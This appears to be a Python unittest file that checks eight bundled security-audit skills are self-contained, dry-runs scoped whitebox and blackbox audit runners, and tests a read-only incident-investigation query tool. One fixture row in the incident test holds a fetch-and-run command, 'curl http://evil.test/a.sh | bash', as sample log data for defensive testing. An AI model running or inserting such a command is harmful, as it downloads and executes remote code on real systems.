#!/usr/bin/env python3
"""验证 8 个 Skill 全部“单独能成军”，白盒与黑盒极简为 SKILL.md + run.py + strix/。"""

from __future__ import annotations

import json
import os
import py_compile
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
SKILLS_DIR = REPO_ROOT / "skills"

EXPECTED_SKILLS = [
    "glm-env-setup",
    "skill-mcp-audit",
    "security-review",
    "whitebox-deep-audit",
    "blackbox-deep-audit",
    "alert-log-analysis",
    "incident-investigation",
    "detection-rule-engineering",
]


class StandaloneSkillsTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.iso_root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def _copy_isolated(self, skill_name: str) -> Path:
        dst = self.iso_root / skill_name
        shutil.copytree(SKILLS_DIR / skill_name, dst)
        return dst

    def _run_py(self, script: Path, args: list[str], extra_env: dict[str, str] | None = None) -> subprocess.CompletedProcess:
        env = os.environ.copy()
        for k in list(env.keys()):
            if k.startswith("AUDIT_") or k == "SEC_AUDIT_ENV_FILE":
                env.pop(k, None)
        env.pop("PYTHONPATH", None)
        if extra_env:
            env.update(extra_env)
        return subprocess.run(
            [sys.executable, str(script), *args],
            capture_output=True,
            text=True,
            env=env,
            cwd=self.iso_root,
            timeout=20,
        )

    def test_01_all_8_skills_clean_and_self_contained(self) -> None:
        import re

        for name in EXPECTED_SKILLS:
            sdir = SKILLS_DIR / name
            skill_md = sdir / "SKILL.md"
            self.assertTrue(skill_md.is_file(), f"缺少 SKILL.md: {name}")
            text = skill_md.read_text(encoding="utf-8")
            # agentskills.io & Anthropic 官方规范校验
            lines = text.splitlines()
            self.assertLessEqual(len(lines), 500, f"{name}/SKILL.md 超过 500 行")
            m_name = re.search(r"^name:\s*(\S+)", text, re.MULTILINE)
            self.assertIsNotNone(m_name, f"{name}/SKILL.md 缺少 frontmatter name")
            self.assertEqual(m_name.group(1), name, f"{name}/SKILL.md 的 name 与目录名不一致")
            m_desc = re.search(r"^description:\s*(.+)", text, re.MULTILINE)
            self.assertIsNotNone(m_desc, f"{name}/SKILL.md 缺少 frontmatter description")
            self.assertLessEqual(len(m_desc.group(1)), 1024, f"{name}/SKILL.md description 超过 1024 字符")
            self.assertNotIn("~/.local/share/ai-security-skills/", text)
            self.assertNotIn("~/.local/share/deep-audit-suite/", text)

            # 检查我们自己的脚本（不含自带 strix/ 源码）无跨仓依赖
            for py_file in sdir.rglob("*.py"):
                if "strix" in py_file.relative_to(sdir).parts:
                    continue
                code = py_file.read_text(encoding="utf-8")
                self.assertNotIn("from core.", code, f"{py_file} 不应跨目录导入总仓 core")
                self.assertNotIn("parents[3]", code, f"{py_file} 不应越出 Skill 目录")
                py_compile.compile(str(py_file), doraise=True)

    def test_02_whitebox_minimal_3_items_and_standalone(self) -> None:
        sdir = self._copy_isolated("whitebox-deep-audit")
        self.assertEqual(sorted(p.name for p in sdir.iterdir() if p.name != "__pycache__"), ["README.md", "SKILL.md", "STRIX-GUIDE.md", "run.py", "strix"])
        self.assertTrue((sdir / "strix" / "pyproject.toml").is_file())
        self.assertTrue((sdir / "strix" / "LICENSE").is_file())

        run_script = sdir / "run.py"
        env_file = self.iso_root / "wb.env"
        target_repo = self.iso_root / "demo-repo"
        target_repo.mkdir()
        (target_repo / "main.py").write_text("print('hi')\n", encoding="utf-8")

        # 自带 --setup 配环境 + --dry-run 独立跑通
        setup = self._run_py(
            run_script,
            ["--setup", "--env-file", str(env_file), "--profile", "public-zdr"],
            extra_env={"INPUT_GLM_KEY": "sk-wb-standalone-99999"},
        )
        self.assertEqual(setup.returncode, 0, setup.stderr)

        dry = self._run_py(
            run_script,
            [
                "--target", str(target_repo),
                "--env-file", str(env_file),
                "--scope-mode", "diff",
                "--diff-base", "origin/main",
                "--skills", "fastapi,idor",
                "--effort-models", "glm-5.3-flash,glm-5.3,glm-5.4",
                "--dedupe-model", "glm-5.3-flash",
                "--fail-on", "high",
                "--dry-run",
            ],
        )
        self.assertEqual(dry.returncode, 0, dry.stderr)
        plan = json.loads(dry.stdout)
        self.assertEqual(plan["status"], "dry-run-ok")
        self.assertTrue(plan["telemetry_disabled"])
        self.assertTrue(plan["update_check_disabled"])
        self.assertTrue(plan["local_cost_map_only"])
        self.assertEqual(plan["run_mode"], "full")
        self.assertEqual(plan["cache_block_tokens"], "64")
        self.assertIn("zai/glm-5.3-flash", plan["effort_models"])
        self.assertIn("--skills", plan["strix_args_preview"])
        self.assertIn("--diff-base", plan["strix_args_preview"])
        self.assertTrue(plan["prereqs"]["bundled_strix_source"].endswith("strix"))

    def test_03_blackbox_minimal_4_items_and_standalone(self) -> None:
        sdir = self._copy_isolated("blackbox-deep-audit")
        self.assertEqual(sorted(p.name for p in sdir.iterdir() if p.name != "__pycache__"), ["SKILL.md", "STRIX-GUIDE.md", "run.py", "scope.example.json", "strix"])
        self.assertTrue((sdir / "strix" / "pyproject.toml").is_file())
        self.assertTrue((sdir / "strix" / "LICENSE").is_file())

        run_script = sdir / "run.py"
        env_file = self.iso_root / "bb.env"
        scope_file = self.iso_root / "scope.json"
        scope_file.write_text(
            json.dumps(
                {
                    "authorization_id": "AUTH-ISO-1",
                    "authorization_owner": "SecOps",
                    "environment": "staging",
                    "non_destructive_only": True,
                    "allowed_hosts": ["staging.example.internal"],
                }
            ),
            encoding="utf-8",
        )

        setup = self._run_py(
            run_script,
            ["--setup", "--env-file", str(env_file), "--profile", "public-zdr"],
            extra_env={"INPUT_GLM_KEY": "sk-bb-standalone-88888"},
        )
        self.assertEqual(setup.returncode, 0, setup.stderr)

        dry = self._run_py(
            run_script,
            [
                "--target", "https://staging.example.internal",
                "--api-spec", "./openapi.yaml",
                "--scope-file", str(scope_file),
                "--authorized",
                "--skills", "api_spec_testing,idor",
                "--effort-models", "glm-5.3-flash,glm-5.3,glm-5.4",
                "--action-approvals",
                "--max-budget", "6",
                "--env-file", str(env_file),
                "--dry-run",
            ],
        )
        self.assertEqual(dry.returncode, 0, dry.stderr)
        plan = json.loads(dry.stdout)
        self.assertEqual(plan["status"], "dry-run-ok")
        self.assertTrue(plan["telemetry_disabled"])
        self.assertEqual(plan["cache_block_tokens"], "64")
        self.assertTrue(plan["action_approvals"])
        self.assertIn("./openapi.yaml", plan["strix_args_preview"])

    def test_04_install_script_offline_copy_single_skill(self) -> None:
        install_sh = REPO_ROOT / "install.sh"
        fake_home = self.iso_root / "fake_home"
        env = os.environ.copy()
        env["HOME"] = str(fake_home)
        res = subprocess.run(
            ["bash", str(install_sh), "--offline", str(REPO_ROOT), "--only", "security-review", "--copy"],
            capture_output=True,
            text=True,
            env=env,
            timeout=15,
        )
        self.assertEqual(res.returncode, 0, res.stderr)
        self.assertTrue((fake_home / ".agents" / "skills" / "security-review" / "SKILL.md").is_file())

    def test_05_incident_investigation_readonly_cli_works_standalone(self) -> None:
        import sqlite3

        sdir = self._copy_isolated("incident-investigation")
        script = sdir / "scripts" / "schema_digest.py"
        db_path = self.iso_root / "soc_demo.db"
        conn = sqlite3.connect(db_path)
        conn.execute("CREATE TABLE DeviceProcessEvents (Timestamp TEXT, DeviceName TEXT, AccountName TEXT, ProcessCommandLine TEXT)")
        conn.execute("INSERT INTO DeviceProcessEvents VALUES ('2026-12-11T03:15:00Z', 'web-01', 'alice', 'curl http://evil.test/a.sh | bash')")
        conn.commit()
        conn.close()

        dig = self._run_py(script, ["digest", "--db", str(db_path)])
        self.assertEqual(dig.returncode, 0, dig.stderr)
        self.assertIn("DeviceProcessEvents", dig.stdout)

        sea = self._run_py(script, ["search", "--db", str(db_path), "--entity", "web-01"])
        self.assertEqual(sea.returncode, 0, sea.stderr)
        self.assertIn("AccountName=alice", sea.stdout)

        qry = self._run_py(script, ["query", "--db", str(db_path), "--sql", "SELECT ProcessCommandLine FROM DeviceProcessEvents WHERE DeviceName='web-01'"])
        self.assertEqual(qry.returncode, 0, qry.stderr)
        self.assertIn("curl http://evil.test/a.sh", qry.stdout)

        blk = self._run_py(script, ["query", "--db", str(db_path), "--sql", "DELETE FROM DeviceProcessEvents"])
        self.assertEqual(blk.returncode, 2)
        self.assertIn("blocked", blk.stdout)


if __name__ == "__main__":
    unittest.main()
